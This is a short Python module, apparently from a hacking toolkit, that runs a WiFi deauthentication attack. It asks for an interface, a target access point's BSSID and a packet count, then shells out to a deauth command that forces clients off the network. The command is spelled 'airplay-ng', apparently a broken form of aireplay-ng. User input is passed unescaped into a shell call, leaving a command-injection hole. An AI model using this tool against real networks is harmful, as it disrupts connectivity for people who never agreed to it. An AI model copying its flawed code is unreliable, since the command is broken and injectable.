# Tool 3: WiFi Deauthentication Attack
from subprocess import run

from pyinputplus import inputInt, inputStr

from core import IS_LNX, IS_MAC, IS_WIN, RS, C, G, R, Y


def deauth_attack():
  """WiFi Deauth Attack Function"""
  print(f"\n{G}[+] Starting WiFi Deauthentication Attack...{RS}")
  
  # Check if interface is available
  if IS_LNX or IS_MAC:
    iface = inputStr(f"{Y} Enter interface (e.g. wlan0): {RS}")
    if not iface:
      print(f"{R}[!] Interface is required.{RS}")
      return
    
    bssid = inputStr(f"{Y} Enter Target BSSID: {RS}")
    if not bssid:
      print(f"{R}[!] BSSID is required.{RS}")
      return
    
    count = inputInt(f"{Y} Enter number of packets (default 100): {RS}", default=100)
    
    try:
      cmd = f"airplay-ng -0 {count} -a {bssid} {iface}"
      print(f"{G}[+] CMD: {C}{cmd}{RS}")
      run(cmd, shell=True)
    except Exception as e:
      print(f"{R}[!] ERROR: {e}{RS}")
  
  elif IS_WIN:
    print(f"{R}[!] Deauth attack is only supported on Linux/MacOS.{RS}")
  
  else:
    print(f"{R}[!] Unsupported OS for this feature.{RS}")
